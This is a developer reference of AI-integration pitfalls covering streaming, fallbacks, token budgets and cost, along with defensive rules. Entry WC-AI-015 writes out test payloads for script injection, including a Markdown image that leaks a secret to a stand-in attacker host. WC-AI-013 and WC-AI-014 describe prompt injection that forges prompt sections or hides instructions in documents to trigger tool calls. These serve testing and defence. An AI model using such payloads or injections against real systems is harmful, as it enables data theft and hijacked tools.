# AI integration pitfalls

Calling language models from a web app: streaming, fallbacks, budgets, prompts, output
handling and cost. Provider parameters and model names change fast: always check current
provider docs. Entry format: see `README.md`.

### WC-AI-001 · Retries and fallbacks outlive the function timeout
- applies: ai-app, ai · phase: P2 · stack: vercel · severity: P1
- symptom: the fallback model is still running when the platform kills the function
- cause: each attempt had its own timeout; their sum exceeded the function's maximum duration, while the commit message claimed a margin
- rule: Give all attempts of one request a shared time budget below the function's maximum duration (leave a safety margin), stop trying when the remaining budget is below a floor, and set the duration explicitly for slow routes (check current platform limits).
- check: test: unit test asserting the total budget plus margin is below the configured `maxDuration`; test that no new attempt starts once the budget is nearly spent
- source: Atlas audit BE-07 · Atlas bbc52e2 · user guide h2

### WC-AI-002 · Function region blocked by the model provider
- applies: ai-app, ai · phase: P2, P4 · stack: vercel · severity: P1
- symptom: the provider rejects requests from the deployment's region; it works locally
- cause: default function region in a location the provider does not serve
- rule: When a provider restricts regions, pin the function region explicitly, and otherwise place functions near the database; verify after deploy.
- check: review: call the authenticated model-check diagnostics on the preview and production after deploy
- source: Atlas audit BE-07 · user guide h2

### WC-AI-003 · Reasoning consumes the whole output budget
- applies: ai-app, ai · phase: P2 · stack: any · severity: P1
- symptom: HTTP 200 with an empty answer, surfacing as a 502 or a blank reply
- cause: for reasoning models the output-token limit includes reasoning tokens
- rule: Budget output tokens generously for reasoning models, control depth with the provider's current effort parameter (check current docs), treat an empty visible answer as a failure that triggers fallback, and alert when output is empty with a length stop reason.
- check: test: unit/route test with a tiny token limit expecting a truncated/empty error, not a success
- source: Atlas audit BE-08 · user guide c6

### WC-AI-004 · Client disconnect does not cancel the upstream call
- applies: ai-app, ai · phase: P2 · stack: any · severity: P1
- symptom: after the user closes the tab, the model keeps generating and billing; the fallback may even start
- cause: `req.signal` not passed to the upstream fetch; no cancel handling in the response stream
- rule: Combine the request's abort signal with a timeout (`AbortSignal.any`), pass it to every upstream call, cancel the upstream body in the stream's `cancel()`, and check `signal.aborted` before each fallback.
- check: test: unit test that an aborted signal prevents the fallback call; `curl -N` streaming route cancelled after 1 s shows upstream abort in logs
- source: Atlas audit BE-09 · user guide c1 · user guide rule 9

### WC-AI-005 · Model chosen before it produced real text
- applies: ai-app, ai · phase: P2 · stack: any · severity: P1
- symptom: a timeout before the first token, or a whitespace-only first chunk, bypasses fallback and the user gets nothing
- cause: the route committed to a model on HTTP 200
- rule: Commit to a model only after its first non-whitespace text (`trim()`), measure the first-chunk timeout from when the request was sent, and fall back before anything has been streamed to the client.
- check: test: unit tests with an upstream that returns 200 then stalls, and one that sends only whitespace; both fall back
- source: Atlas bbc52e2 · Atlas audit BE-10 · user guide c2

### WC-AI-006 · Fallback output spliced into a started stream
- applies: ai-app, ai · phase: P2 · stack: any · severity: P1
- symptom: the answer switches voice half way, or provider-specific parameters break the fallback call
- cause: after the first chunk was sent, a failure started a second model in the same stream
- rule: Never switch models after the first chunk; send an in-band error event (and a short note at the end of the text) instead; strip provider-specific parameters when switching before the first chunk.
- check: test: unit test where the upstream fails after one chunk; output ends with an error event and no second provider call is made
- source: Atlas audit BE-11 · user guide c2

### WC-AI-007 · Message history in the wrong shape for the provider
- applies: ai-app, ai · phase: P2 · stack: any · severity: P2
- symptom: requests are rejected because roles do not alternate or the first message is not from the user
- cause: one history format sent to providers with different rules
- rule: Normalise history per provider in a pure request builder (merge consecutive same-role messages, ensure the first message is from the user), following each provider's current docs.
- check: test: unit test of the request builder with consecutive assistant messages and an assistant-first history
- source: Atlas audit BE-10

### WC-AI-008 · Server-sent events parsed incorrectly
- applies: ai-app, ai · phase: P1, P2 · stack: any · severity: P1
- symptom: missing text, garbled characters, swallowed error or safety frames, false truncation
- cause: splitting each chunk on `\n` directly; ignoring multi-line `data:`, bare `\r`, `\r\n` split across chunks; not flushing the decoder; decoding without `stream: true`
- rule: Parse SSE per the WHATWG spec: decode with `{ stream: true }`, append to a buffer, split complete lines, keep a trailing `\r` for the next chunk, join multi-line `data:` fields, flush the decoder at the end, and handle error and truncation frames explicitly.
- check: test: unit test that feeds a recorded SSE stream split at every possible byte offset (including inside a multi-byte character) and compares the parsed result
- source: Atlas audit BE-11 · Atlas patch F · Atlas audit FE-03 · user guide c5

### WC-AI-009 · Streaming responses buffered by proxies
- applies: ai-app, ai · phase: P2, P4 · stack: any · severity: P2
- symptom: the answer arrives all at once, or idle connections are cut on long generations
- cause: compression or proxy buffering on the stream; no keep-alive comments; payloads containing raw newlines
- rule: Send `Content-Type: text/event-stream; charset=utf-8`, `Cache-Control: no-cache, no-transform`, no content encoding and `X-Accel-Buffering: no`; encode each payload as single-line JSON; send a comment heartbeat on long streams.
- check: review: `curl -i -N -H "Accept-Encoding: gzip, br" <preview>/api/<stream>` shows SSE headers and text arriving incrementally
- source: Atlas audit BE-13 · user guide c5

### WC-AI-010 · Truncated or filtered output saved as complete
- applies: ai-app, ai · phase: P2, P3 · stack: any · severity: P1
- symptom: cut-off answers are stored and shown as finished
- cause: the finish or stop reason was never checked
- rule: Check the finish reason of every generation; treat length, token-limit, content-filter, refusal and safety stops as incomplete (check current provider docs for the values), report them, and do not persist them as complete; access optional fields such as final usage-only chunks defensively.
- check: test: route/unit test with a very small token limit expects a TRUNCATED error and no stored record
- source: user guide c7

### WC-AI-011 · Retrying errors that will never succeed
- applies: ai-app, ai · phase: P2 · stack: any · severity: P2
- symptom: quota errors are retried in a loop; overload errors are not retried at all
- cause: every 4xx/5xx treated the same
- rule: Map provider errors into retryable (rate limited, overloaded; honour `Retry-After`, back off) and non-retryable (quota exhausted, invalid request), per the provider's current error docs.
- check: test: unit test of the error classifier with recorded error bodies for retryable and non-retryable cases
- source: user guide c2

### WC-AI-012 · Prompts with hard-coded state or the oldest facts
- applies: ai-app, data-app/personal-system, ai · phase: P2 · stack: any · severity: P1
- symptom: the assistant states an outdated status; the latest facts are missing
- cause: current state written into the prompt template; `.slice(0, N)` keeps the oldest items
- rule: Generate prompts entirely from data, and select the most recent N items explicitly by time.
- check: test: prompt-builder unit test with a dataset whose newest item is beyond the first N; it appears in the prompt
- source: Atlas audit BE-12

### WC-AI-013 · User content can forge prompt structure
- applies: ai-app, ai · phase: P2 · stack: any · severity: P1
- symptom: a line starting with `#` or a delimiter in user text creates a fake section in the prompt
- cause: untrusted text interpolated into a structured system prompt
- rule: Keep untrusted text in user or tool messages, and escape heading markers and delimiters before embedding it in any structured template.
- check: test: prompt-builder unit test with user text containing `# System` and the delimiter; output has them escaped
- source: Atlas audit BE-12 · user guide c3

### WC-AI-014 · Prompt instructions used as a security boundary
- applies: ai-app, ai, auth · phase: P0, P2 · stack: any · severity: P0
- symptom: injected text in a document or message makes the model call tools or reveal data it should not
- cause: authorisation and safety expressed only in the system prompt; tools with broad rights; invisible Unicode passed through
- rule: Enforce permissions in code, not prompts; give tools least privilege; require human confirmation when untrusted input, sensitive data and an external side effect meet in one action; strip invisible and tag Unicode characters from input.
- check: test: e2e suite of injection fixtures (instructions hidden in a document, zero-width characters) asserting no tool call outside the user's rights
- source: user guide c3 · WCS-01 §3.5

### WC-AI-015 · Model output rendered or executed unsanitised
- applies: ai-app, ai · phase: P1, P2 · stack: any · severity: P0
- symptom: a reply runs script, adds a `javascript:` link, or embeds an image whose URL carries user data to a third party
- cause: model output treated as trusted HTML/Markdown, SQL, shell or file path
- rule: Treat model output as untrusted input: sanitise before rendering, block automatic loading of non-allowlisted images and links, parameterise database writes, and never pass it to `eval`, a shell or a file path.
- check: test: e2e test injecting `<img src=x onerror=alert(1)>`, `[x](javascript:alert(1))` and `![x](https://evil.example/p.png?d=secret)` via a mocked model reply; no script, no `javascript:` href, no request to the third-party host
- source: user guide c3 · WCS-01 §3.5

### WC-AI-016 · Structured output extracted with a greedy regex
- applies: ai-app, ai · phase: P2 · stack: any · severity: P1
- symptom: JSON parsing fails or picks up the wrong object when the model adds text or nests braces
- cause: `/\{.*\}/s` used to find JSON in a reply; result not validated
- rule: Extract JSON with a balanced-brace scan (or the provider's structured-output mode) and validate it with a schema before use.
- check: test: unit tests with nested objects, braces in strings and trailing commentary
- source: Atlas audit BE-14 · WCS-01 §3.5

### WC-AI-017 · Secrets or other users' data in prompts and traces
- applies: ai-app, ai · phase: P2, P4 · stack: any · severity: P0
- symptom: keys appear in a system prompt; prompts with personal data show up in tracing or monitoring tools
- cause: convenience config in prompts; observability defaults that record inputs and outputs
- rule: Never put secrets in prompts, send only the current user's data, and configure tracing and monitoring to drop or redact prompts and completions (check current SDK defaults).
- check: review: `rg -n "(api[_-]?key|secret|token)" <prompt-templates>` prints nothing; a test trace from the preview contains no prompt body
- source: WCS-01 §3.5 · WCS-02 topic 7

### WC-AI-018 · Retrieval filters access after searching
- applies: ai-app, +community, ai, user-content, multi-user · phase: P2, P3 · stack: any · severity: P0
- symptom: answers quote documents from another tenant or user
- cause: global vector search with access filtering applied afterwards; shared index without tenant isolation
- rule: Apply document- or chunk-level access control inside the retrieval query (or use per-tenant indexes), never as a post-filter.
- check: test: retrieval test with fixtures for two tenants; queries as tenant A never return tenant B chunks, even with top-k raised
- source: WCS-01 §3.5

### WC-AI-019 · No per-user limits on model usage
- applies: ai-app, ai, multi-user · phase: P2, P4 · stack: any · severity: P1
- symptom: a script or a loop runs up a large bill overnight
- cause: AI endpoints without rate limits, token budgets, step limits or timeouts
- rule: Put a rate limit, per-request and daily token budgets, a maximum number of agent steps and a timeout on every model endpoint.
- check: test: route test exceeding rate limit, token budget and step limit returns 429 or a clear error; verify budget counters persist across instances
- source: user guide a5 · WCS-01 §3.5

### WC-AI-020 · Model IDs hard-coded
- applies: ai-app, ai · phase: P2, P4 · stack: any · severity: P1
- symptom: the default model is retired or renamed and the feature breaks in production
- cause: model names written in code
- rule: Read model IDs from configuration and verify them after each deploy with an authenticated check.
- check: review: `rg -n "model:\s*['\"]" src/server` prints nothing outside config; post-deploy diagnostics pass on the preview
- source: Atlas b5d69be · Atlas lesson 68

### WC-AI-021 · AI output stored as fact
- applies: ai-app, data-app/personal-system, ai · phase: P2, P3 · stack: any · severity: P1
- symptom: generated text is later read as verified information
- cause: AI-written records saved with the same status as user-entered facts
- rule: Store AI output with the lowest provenance level (for example "pending verification") until a person confirms it, and show the level in the UI.
- check: test: schema test asserting AI-created records default to the lowest provenance level
- source: Atlas ecf372d · Atlas lesson 2.7 provenance pattern

### WC-AI-022 · Long replies push the next request over the contract limit
- applies: ai-app, ai · phase: P1, P2 · stack: any · severity: P1
- symptom: the follow-up request fails with 400 after a long answer
- cause: the assistant's reply, sent back as history, exceeded the per-message limit
- rule: Trim history on the client to the contract's limits before sending (keep the first and latest turns, cut by code point, first message from the user) and tell the user how much was dropped.
- check: test: unit test that sends a maximum-length assistant reply as history and expects a trimmed valid next request
- source: Atlas 68aac19

### WC-AI-023 · Provider code that cannot be tested offline
- applies: ai-app, ai · phase: P2 · stack: any · severity: P2
- symptom: AI routes have no tests, or tests call real providers and need keys
- cause: request building and stream parsing mixed with network calls
- rule: Keep request construction and response/stream parsing as pure functions, test them with recorded fixtures, and keep AI off by default when no key is configured.
- check: test: `npm test` passes with no provider keys set; unit tests import the pure builders and parsers
- source: Atlas lesson 2.7 AI layer pattern · Atlas CI workflow (fcda0f3)

### WC-AI-024 · Third-party tools and MCP servers unpinned
- applies: ai-app, ai · phase: P0, P2 · stack: any · severity: P1
- symptom: a tool server update changes behaviour or adds a malicious tool
- cause: tools and MCP servers loaded by floating version, with credentials in the model's context
- rule: Pin tool and MCP server versions, verify their source, keep credentials in application code rather than the model context, and require confirmation for destructive tools.
- check: review: dependency manifest pins exact versions for tool/MCP packages; review tool definitions for credential exposure
- source: WCS-01 §3.5

### WC-AI-025 · No visibility into model cost and latency
- applies: ai-app, ai · phase: P4 · stack: any · severity: P2
- symptom: costs and slow first tokens are discovered from the invoice or from users
- cause: no per-request record of tokens, latency and time to first token
- rule: Record tokens, total latency and time to first token per request (without prompt content), aggregate per user, and alert on budget thresholds.
- check: review: a request on the preview produces a log or trace entry with tokens, total latency and time to first token, and no prompt text
- source: user guide c6 · WCS-02 topic 7
